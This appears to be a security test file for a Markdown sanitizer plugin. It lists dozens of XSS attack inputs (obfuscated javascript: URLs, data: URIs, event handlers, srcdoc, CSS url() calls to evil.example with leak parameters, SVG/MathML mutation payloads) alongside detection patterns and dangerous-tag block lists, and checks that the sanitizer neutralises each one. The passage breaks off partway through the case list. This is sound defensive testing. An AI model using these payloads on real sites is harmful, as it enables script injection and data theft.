import type { Comment, Element, Nodes, Properties, Root, RootContent, Text } from 'hast';
import type {
  BlockContent,
  Blockquote,
  DefinitionContent,
  Root as MdastRoot,
  ThematicBreak,
} from 'mdast';

import { execSync } from 'node:child_process';
import os from 'node:os';

import { RawParserRehypePlugin } from '../../packages/core-plugins/src/plugins/rehype/raw-parser';
import {
  SanitizerRehypePlugin,
  type SanitizerRehypePluginConfig,
} from '../../packages/core-plugins/src/plugins/rehype/sanitizer';
import { PatchesRemarkPlugin } from '../../packages/core-plugins/src/plugins/remark/patches';
import { SyntaxFootnoteRemarkPlugin } from '../../packages/core-plugins/src/plugins/remark/syntax-footnote';
import { SyntaxMathRemarkPlugin } from '../../packages/core-plugins/src/plugins/remark/syntax-math';
import { SyntaxTableRemarkPlugin } from '../../packages/core-plugins/src/plugins/remark/syntax-table';
import { SyntaxTaskListRemarkPlugin } from '../../packages/core-plugins/src/plugins/remark/syntax-task-list';
import { MarkdownCompiler } from '../../packages/core/src/states/hast/block-compiler/exports';
import {
  createHastProjection,
  getTextUnits,
  getTextWords,
  getTextWordStart,
  sizeOfHast,
  sliceHast,
} from '../../packages/hast/src';
import { processMdast } from '../../packages/mdast/src';
import { cloneDeep, isEqual, isEqualWith } from '../../packages/utils/src';

interface AttackCase {
  id: string;
  category: string;
  mode: 'markdown' | 'hast';
  input: string | Root;
  config?: SanitizerRehypePluginConfig;
  assertSafe: (tree: Root) => string | null;
}

interface BenignCase {
  id: string;
  category: string;
  input: string;
  config?: SanitizerRehypePluginConfig;
  remarks?: 'math' | 'patches' | 'gfm';
  assertPreserved: (tree: Root) => string | null;
}

interface BoundaryCase {
  id: string;
  area: 'hast' | 'utils-clone' | 'utils-compare' | 'mdast';
  run: () => string | null;
}

const walkElements = (node: Nodes, visit: (el: Element) => void): void => {
  if (node.type === 'element') {
    visit(node);
  }

  if ('children' in node && Array.isArray(node.children)) {
    for (const child of node.children) {
      walkElements(child, visit);
    }
  }
};

const walkComments = (node: Nodes, visit: (c: Comment) => void): void => {
  if (node.type === 'comment') {
    visit(node);
  }

  if ('children' in node && Array.isArray(node.children)) {
    for (const child of node.children) {
      walkComments(child, visit);
    }
  }
};

const collectText = (node: Nodes): string => {
  if (node.type === 'text') {
    return node.value;
  }

  if ('children' in node && Array.isArray(node.children)) {
    return node.children.map(collectText).join('');
  }

  return '';
};

const findElements = (tree: Root, tagName?: string): Element[] => {
  const result: Element[] = [];

  walkElements(tree, (el) => {
    if (!tagName || el.tagName.toLowerCase() === tagName.toLowerCase()) {
      result.push(el);
    }
  });

  return result;
};

const DANGEROUS_URL_PATTERN =
  // oxlint-disable-next-line eslint/no-control-regex -- Intentional control-character pattern for security audit verification.
  /^[\u0000-\u0020]*(?:javascript|vbscript|livescript|mocha|file|blob)\s*:/i;

const DANGEROUS_DATA_PATTERN =
  // oxlint-disable-next-line eslint/no-control-regex -- Intentional control-character pattern for security audit verification.
  /^[\u0000-\u0020]*data\s*:(?!image\/(?:png|jpeg|jpg|gif|webp|avif|bmp|x-icon|vnd\.microsoft\.icon)\s*;)/i;

const DANGEROUS_STYLE_PATTERN =
  /(?:url\s*\(|expression\s*\(|@import|behavior\s*:|-moz-binding|javascript\s*:|vbscript\s*:|position\s*:\s*(?:fixed|absolute|sticky)|z-index\s*:|image-set\s*\(|\\[0-9a-f]{1,6})/i;

const DANGEROUS_TAGS = new Set([
  'script',
  'style',
  'iframe',
  'object',
  'embed',
  'applet',
  'base',
  'meta',
  'link',
  'form',
  'template',
  'svg',
  'math',
  'noscript',
  'noembed',
  'noframes',
  'xmp',
  'plaintext',
]);

const URL_PROP_KEYS = new Set([
  'href',
  'src',
  'srcset',
  'action',
  'formaction',
  'cite',
  'longdesc',
  'poster',
  'background',
  'xlinkhref',
  'ping',
  'data',
]);

const checkNoDangerousArtifacts = (
  tree: Root,
  options: {
    allowForm?: boolean;
    allowSvg?: boolean;
    allowIframe?: boolean;
    forbidTextSubstrings?: string[];
  } = {},
): string | null => {
  let violation: string | null = null;

  walkElements(tree, (el) => {
    if (violation) return;

    const lowerTag = el.tagName.toLowerCase();

    if (
      DANGEROUS_TAGS.has(lowerTag) &&
      !(options.allowForm && lowerTag === 'form') &&
      !(options.allowSvg && lowerTag === 'svg') &&
      !(options.allowIframe && lowerTag === 'iframe')
    ) {
      violation = `dangerous element <${el.tagName}> survived`;
      return;
    }

    const props = el.properties ?? {};

    for (const [key, rawValue] of Object.entries(props)) {
      const lowerKey = key.toLowerCase();

      if (lowerKey.startsWith('on') && lowerKey.length > 2) {
        violation = `event handler property ${key} survived on <${el.tagName}>`;
        return;
      }

      if (lowerKey === 'srcdoc') {
        violation = `srcdoc property survived on <${el.tagName}>`;
        return;
      }

      if (lowerKey === 'style') {
        const styleText = Array.isArray(rawValue) ? rawValue.join(' ') : String(rawValue ?? '');

        if (DANGEROUS_STYLE_PATTERN.test(styleText)) {
          violation = `dangerous style "${styleText}" survived on <${el.tagName}>`;
          return;
        }
      }

      if (URL_PROP_KEYS.has(lowerKey)) {
        const values = Array.isArray(rawValue) ? rawValue : [rawValue];

        for (const item of values) {
          const val = String(item ?? '').trim();
          // oxlint-disable-next-line eslint/no-control-regex -- Strip ASCII controls when inspecting URL protocols.
          const stripped = val.replace(/[\u0000-\u001f\u007f]+/g, '');

          if (
            DANGEROUS_URL_PATTERN.test(stripped) ||
            DANGEROUS_DATA_PATTERN.test(stripped) ||
            /javascript\s*:/i.test(stripped) ||
            /vbscript\s*:/i.test(stripped) ||
            /data\s*:\s*(?:text\/html|image\/svg\+xml|text\/javascript|application\/)/i.test(
              stripped,
            )
          ) {
            violation = `dangerous URL in ${key}="${val}" survived on <${el.tagName}>`;
            return;
          }
        }
      }
    }
  });

  if (!violation) {
    walkComments(tree, (c) => {
      if (violation) return;

      if (c.value.includes('-->') || c.value.includes('--!>')) {
        violation = `comment breakout sequence survived: ${c.value}`;
      }
    });
  }

  if (!violation && options.forbidTextSubstrings) {
    const fullText = collectText(tree);

    for (const forbidden of options.forbidTextSubstrings) {
      if (fullText.includes(forbidden)) {
        violation = `stripped-tag payload text "${forbidden}" leaked into output: "${fullText}"`;
        break;
      }
    }
  }

  return violation;
};

const runSanitizeMarkdown = (
  text: string,
  config: SanitizerRehypePluginConfig = {},
  remarksMode?: BenignCase['remarks'],
): Root => {
  const remarks =
    remarksMode === 'math'
      ? [new SyntaxMathRemarkPlugin()]
      : remarksMode === 'patches'
        ? [new PatchesRemarkPlugin({ patches: [{ key: 'middle', range: [1, 4] }] })]
        : remarksMode === 'gfm'
          ? [
              new SyntaxTableRemarkPlugin(),
              new SyntaxTaskListRemarkPlugin(),
              new SyntaxFootnoteRemarkPlugin(),
            ]
          : [];

  return MarkdownCompiler.build({
    text,
    remarks,
    rehypes: [new RawParserRehypePlugin(), new SanitizerRehypePlugin(config)],
  });
};

const runSanitizeHast = (tree: Root, config: SanitizerRehypePluginConfig = {}): Root => {
  const plugin = new SanitizerRehypePlugin(config);
  const transformer = (plugin.plugin as () => (tree: Root) => Root)();

  return transformer(cloneDeep(tree));
};

const hRoot = (...children: RootContent[]): Root => ({ type: 'root', children });
const hEl = (
  tagName: string,
  properties: Properties = {},
  children: Element['children'] = [],
): Element => ({
  type: 'element',
  tagName,
  properties,
  children,
});
const hText = (value: string): Text => ({ type: 'text', value });

const ATTACK_CASES: AttackCase[] = [
  // 1. Obfuscated & dangerous protocols on href (Markdown + Raw HTML + Direct HAST)
  {
    id: 'proto-href-js-md',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '[click](javascript:audit-marker)',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-upper-html',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="JaVaScRiPt:audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-tab-html',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="java\tscript:audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-newline-html',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="java\nscript:audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-cr-html',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="java\rscript:audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-hex-entity',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="&#x6a;avascript:audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-dec-entity-nosemi',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="&#106&#97&#118&#97&#115&#99&#114&#105&#112&#116&#58audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-colon-entity',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="javascript&colon;audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-tab-entity',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="java&#x09;script:audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-ctrl-leading',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="&#x01;&#x02;javascript:audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-leading-space',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="   javascript:audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-vbscript',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="vbscript:audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-data-html',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="data:text/html,<script>audit-marker</script>">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-data-b64',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="data:text/html;base64,YXVkaXQtbWFya2Vy">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-file',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="file:///etc/passwd">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-blob',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="blob:https://example.com/1234">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-comment-slash',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<a href="javascript://%0aaudit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-hast-nullbyte',
    category: 'protocol-obfuscation',
    mode: 'hast',
    input: hRoot(hEl('a', { href: '\u0000javascript:audit-marker' }, [hText('click')])),
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-href-js-hast-entity-unparsed',
    category: 'protocol-obfuscation',
    mode: 'hast',
    input: hRoot(hEl('a', { href: '&#x6a;avascript:audit-marker' }, [hText('click')])),
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-cite-js',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<blockquote cite="javascript:audit-marker">q</blockquote>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'proto-longdesc-js',
    category: 'protocol-obfuscation',
    mode: 'markdown',
    input: '<img src="https://example.com/a.png" longdesc="javascript:audit-marker" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },

  // 2. Dangerous data: URIs on <img src> & Markdown images
  {
    id: 'data-img-html',
    category: 'data-uri-src',
    mode: 'markdown',
    input: '<img src="data:text/html,<script>audit-marker</script>" alt="x" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'data-img-html-b64',
    category: 'data-uri-src',
    mode: 'markdown',
    input: '<img src="data:text/html;base64,YXVkaXQtbWFya2Vy" alt="x" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'data-img-svg-raw',
    category: 'data-uri-src',
    mode: 'markdown',
    input: '<img src="data:image/svg+xml,<svg onload=audit-marker>" alt="x" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'data-img-svg-b64',
    category: 'data-uri-src',
    mode: 'markdown',
    input: '<img src="data:image/svg+xml;base64,YXVkaXQtbWFya2Vy" alt="x" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'data-img-svg-md',
    category: 'data-uri-src',
    mode: 'markdown',
    input: '![xss](data:image/svg+xml,%3Csvg%20onload%3Daudit-marker%3E)',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'data-img-js',
    category: 'data-uri-src',
    mode: 'markdown',
    input: '<img src="data:text/javascript,audit-marker" alt="x" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'data-img-xhtml',
    category: 'data-uri-src',
    mode: 'markdown',
    input:
      '<img src="data:application/xhtml+xml,<html xmlns=http://www.w3.org/1999/xhtml><script>audit-marker</script></html>" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'data-img-svg-upper',
    category: 'data-uri-src',
    mode: 'markdown',
    input: '<img src="DATA:IMAGE/SVG+XML;base64,PHN2Zz4=" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'data-img-no-mime',
    category: 'data-uri-src',
    mode: 'markdown',
    input: '<img src="data:,<script>audit-marker</script>" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'data-img-png-non-b64-script',
    category: 'data-uri-src',
    mode: 'markdown',
    input: '<img src="data:image/png,<script>audit-marker</script>" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'data-img-js-src',
    category: 'data-uri-src',
    mode: 'markdown',
    input: '<img src="javascript:audit-marker" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },

  // 3. Unchecked URL attributes (srcSet, action, formAction, xlinkHref, etc.)
  {
    id: 'url-attr-srcset-js',
    category: 'unchecked-url-attrs',
    mode: 'markdown',
    input:
      '<picture><source srcset="javascript:audit-marker 1x"><img src="https://example.com/a.png"></picture>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'url-attr-srcset-data-svg',
    category: 'unchecked-url-attrs',
    mode: 'markdown',
    input:
      '<picture><source srcset="data:image/svg+xml,<svg onload=audit-marker> 1x"><img src="https://example.com/a.png"></picture>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'url-attr-srcset-mixed',
    category: 'unchecked-url-attrs',
    mode: 'markdown',
    input:
      '<picture><source srcset="https://example.com/a.png 1x, javascript:audit-marker 2x"><img src="https://example.com/a.png"></picture>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'url-attr-srcset-data-html',
    category: 'unchecked-url-attrs',
    mode: 'markdown',
    input:
      '<picture><source srcset="data:text/html;base64,YXVkaXQtbWFya2Vy 1x"><img src="https://example.com/a.png"></picture>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'url-attr-action-div-js',
    category: 'unchecked-url-attrs',
    mode: 'markdown',
    input: '<div action="javascript:audit-marker">click</div>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'url-attr-action-a-vbscript',
    category: 'unchecked-url-attrs',
    mode: 'markdown',
    input: '<a action="vbscript:audit-marker">click</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'url-attr-action-form-js',
    category: 'unchecked-url-attrs',
    mode: 'markdown',
    input: '<form action="javascript:audit-marker"><p>go</p></form>',
    config: { allowedTags: ['form'] },
    assertSafe: (t) => checkNoDangerousArtifacts(t, { allowForm: true }),
  },
  {
    id: 'url-attr-action-form-data',
    category: 'unchecked-url-attrs',
    mode: 'markdown',
    input: '<form action="data:text/html,<script>audit-marker</script>"><p>go</p></form>',
    config: { allowedTags: ['form'] },
    assertSafe: (t) => checkNoDangerousArtifacts(t, { allowForm: true }),
  },
  {
    id: 'url-attr-action-entity-obf',
    category: 'unchecked-url-attrs',
    mode: 'markdown',
    input: '<div action="&#x6a;avascript:audit-marker">click</div>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'url-attr-formaction-fallback',
    category: 'unchecked-url-attrs',
    mode: 'hast',
    input: hRoot(hEl('button', { formAction: 'javascript:audit-marker' }, [hText('go')])),
    config: {
      fallback: {
        tagNames: ['button'],
        attributes: { button: ['formAction'] },
      },
    },
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'url-attr-xlinkhref-fallback',
    category: 'unchecked-url-attrs',
    mode: 'hast',
    input: hRoot(hEl('a', { xLinkHref: 'javascript:audit-marker' }, [hText('go')])),
    config: {
      fallback: {
        tagNames: ['a'],
        attributes: { a: ['xLinkHref'] },
      },
    },
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },

  // 4. Inline CSS / style attribute injection on <span>
  {
    id: 'css-url-js',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="background:url(javascript:audit-marker)">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-url-exfil',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="background-image:url(\'https://evil.example/leak?c=1\')">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-expression',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="width:expression(audit-marker)">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-moz-binding',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="-moz-binding:url(https://evil.example/xbl.xml#xss)">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-behavior',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="behavior:url(xss.htc)">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-ui-redress-fixed',
    category: 'style-injection',
    mode: 'markdown',
    input:
      '<span style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:999999">overlay</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-hex-escape-url',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="background:\\75\\72\\6c(javascript:audit-marker)">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-comment-split-url',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="background:u/*c*/rl(javascript:audit-marker)">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-import',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="@import url(https://evil.example/a.css)">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-image-set',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="background-image:image-set(url(https://evil.example/a.png) 1x)">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-mixed-safe-unsafe',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="color: red; background-image: url(https://evil.example/leak)">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'css-entity-encoded-url',
    category: 'style-injection',
    mode: 'markdown',
    input: '<span style="background:&#x75;rl(javascript:audit-marker)">x</span>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },

  // 5. Event handlers & srcdoc (raw HTML + direct HAST + case bypass)
  {
    id: 'event-img-onerror',
    category: 'event-and-srcdoc',
    mode: 'markdown',
    input: '<img src="x" onerror="audit-marker" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'event-img-slash-obf',
    category: 'event-and-srcdoc',
    mode: 'markdown',
    input: '<img/onerror=audit-marker/src=x>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'event-div-upper-onclick',
    category: 'event-and-srcdoc',
    mode: 'markdown',
    input: '<div ONCLICK="audit-marker" OnMouseOver="audit-marker">hi</div>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'event-details-ontoggle',
    category: 'event-and-srcdoc',
    mode: 'markdown',
    input: '<details open ontoggle="audit-marker"><summary>s</summary></details>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'event-a-onfocus-autofocus',
    category: 'event-and-srcdoc',
    mode: 'markdown',
    input: '<a href="https://example.com" onfocus="audit-marker" autofocus>x</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'event-hast-camelcase',
    category: 'event-and-srcdoc',
    mode: 'hast',
    input: hRoot(hEl('div', { onClick: 'audit-marker', ONERROR: 'audit-marker' }, [hText('hi')])),
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'event-hast-fallback-bypass',
    category: 'event-and-srcdoc',
    mode: 'hast',
    input: hRoot(
      hEl('div', { onClick: 'audit-marker', srcDoc: '<script>audit-marker</script>' }, [
        hText('hi'),
      ]),
    ),
    config: {
      fallback: {
        tagNames: ['div'],
        attributes: { div: ['onClick', 'srcDoc'] },
      },
    },
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'srcdoc-iframe-default',
    category: 'event-and-srcdoc',
    mode: 'markdown',
    input: '<iframe srcdoc="<script>audit-marker</script>">fallback</iframe>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['fallback'] }),
  },
  {
    id: 'srcdoc-iframe-allowed-tags',
    category: 'event-and-srcdoc',
    mode: 'markdown',
    input:
      '<iframe srcdoc="<script>audit-marker</script>" src="data:text/html,<script>audit-marker</script>"></iframe>',
    config: { allowedTags: ['iframe'] },
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'srcdoc-iframe-fallback',
    category: 'event-and-srcdoc',
    mode: 'hast',
    input: hRoot(
      hEl('iframe', {
        srcDoc: '<script>audit-marker</script>',
        src: 'data:text/html,<script>audit-marker</script>',
      }),
    ),
    config: {
      fallback: {
        tagNames: ['iframe'],
        attributes: { iframe: ['srcDoc', 'src'] },
      },
    },
    assertSafe: (t) => checkNoDangerousArtifacts(t, { allowIframe: true }),
  },

  // 6. Dangerous executable / rawtext tag stripping & content leakage
  {
    id: 'strip-script-lower',
    category: 'dangerous-tags-strip',
    mode: 'markdown',
    input: '<script>alert("xss-script")</script>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['xss-script'] }),
  },
  {
    id: 'strip-script-upper-hast',
    category: 'dangerous-tags-strip',
    mode: 'hast',
    input: hRoot(hEl('SCRIPT', {}, [hText('alert("upper-script")')])),
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['upper-script'] }),
  },
  {
    id: 'strip-style-leak',
    category: 'dangerous-tags-strip',
    mode: 'markdown',
    input: '<style>body{background:url(https://evil.example/css)}</style>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['evil.example'] }),
  },
  {
    id: 'strip-style-upper-hast',
    category: 'dangerous-tags-strip',
    mode: 'hast',
    input: hRoot(hEl('STYLE', {}, [hText('body{color:red}')])),
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['color:red'] }),
  },
  {
    id: 'strip-noscript-leak',
    category: 'dangerous-tags-strip',
    mode: 'markdown',
    input: '<noscript><img src="x" onerror="audit-marker">secret-noscript</noscript>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['secret-noscript'] }),
  },
  {
    id: 'strip-noembed-leak',
    category: 'dangerous-tags-strip',
    mode: 'markdown',
    input: '<noembed><script>alert("noembed")</script></noembed>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['noembed'] }),
  },
  {
    id: 'strip-noframes-leak',
    category: 'dangerous-tags-strip',
    mode: 'markdown',
    input: '<noframes><script>alert("noframes")</script></noframes>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['noframes'] }),
  },
  {
    id: 'strip-xmp-leak',
    category: 'dangerous-tags-strip',
    mode: 'markdown',
    input: '<xmp><script>alert("xmp")</script></xmp>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['alert("xmp")'] }),
  },
  {
    id: 'strip-plaintext-leak',
    category: 'dangerous-tags-strip',
    mode: 'markdown',
    input: '<plaintext><script>alert("plaintext")</script>',
    assertSafe: (t) =>
      checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['alert("plaintext")'] }),
  },
  {
    id: 'strip-object-leak',
    category: 'dangerous-tags-strip',
    mode: 'markdown',
    input: '<object data="javascript:audit-marker">obj-fallback</object>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['obj-fallback'] }),
  },
  {
    id: 'strip-embed',
    category: 'dangerous-tags-strip',
    mode: 'markdown',
    input: '<embed src="javascript:audit-marker" type="text/html" />',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'strip-template-hast-children',
    category: 'dangerous-tags-strip',
    mode: 'hast',
    input: hRoot(hEl('template', {}, [hText('tpl-payload')])),
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['tpl-payload'] }),
  },
  {
    id: 'strip-applet-leak',
    category: 'dangerous-tags-strip',
    mode: 'markdown',
    input: '<applet code="Evil.class">applet-fallback</applet>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['applet-fallback'] }),
  },

  // 7. Nested / malformed HTML, SVG / MathML, mXSS, comments
  {
    id: 'malformed-unclosed-script',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input: '<script>alert("unclosed")',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['unclosed'] }),
  },
  {
    id: 'malformed-nested-script',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input: '<scr<script>ipt>alert("nested")</script>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'svg-onload',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input: '<svg onload="audit-marker"><circle r="10"/></svg>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'svg-script',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input: '<svg><script>alert("svg-script")</script></svg>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['svg-script'] }),
  },
  {
    id: 'svg-style-mxss',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input: '<svg><style><img src=x onerror=audit-marker></style></svg>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'svg-foreignobject-iframe',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input:
      '<svg><foreignObject><iframe srcdoc="<script>audit-marker</script>">fo</iframe></foreignObject></svg>',
    assertSafe: (t) => checkNoDangerousArtifacts(t, { forbidTextSubstrings: ['fo'] }),
  },
  {
    id: 'svg-animate-href',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input: '<svg><a xlink:href="javascript:audit-marker"><text>x</text></a></svg>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'mathml-mxss',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input:
      '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=audit-marker&gt;">',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'mathml-href-js',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input: '<math href="javascript:audit-marker"><mi>x</mi></math>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'comment-bang-breakout',
    category: 'malformed-svg-mathml',
    mode: 'hast',
    input: hRoot({ type: 'comment', value: 'x --!><script>audit-marker</script>' }),
    config: { fallback: { allowComments: true } },
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'duplicate-href-attr',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input: '<a href="javascript:audit-marker" href="https://example.com">x</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },
  {
    id: 'attr-quote-gt-injection',
    category: 'malformed-svg-mathml',
    mode: 'markdown',
    input: '<a title=">" onclick="audit-marker" href="https://example.com">x</a>',
    assertSafe: (t) => checkNoDangerousArtifacts(t),
  },

  // 8. DOM Clobbering protection
  {
    id: 'clobber-id-location',
    category: 'dom-clobbering',
    mode: 'markdown',
    input: '<a id="location" href="https://example.com">x</a>',
    assertSafe: (t) => {
      const a = findElements(t, 'a')[0];
      if (!a) return 'expected <a>';
      if (a.properties?.id !== 'user-content-location') {
        return `expected clobber-prefixed id, got ${String(a.properties?.id)}`;
      }
      return null;
    },
  },
  {
    id: 'clobber-name-body',
    category: 'dom-clobbering',
    mode: 'markdown',
    input: '<img name="body" src="https://example.com/a.png" />',
    assertSafe: (t) => {
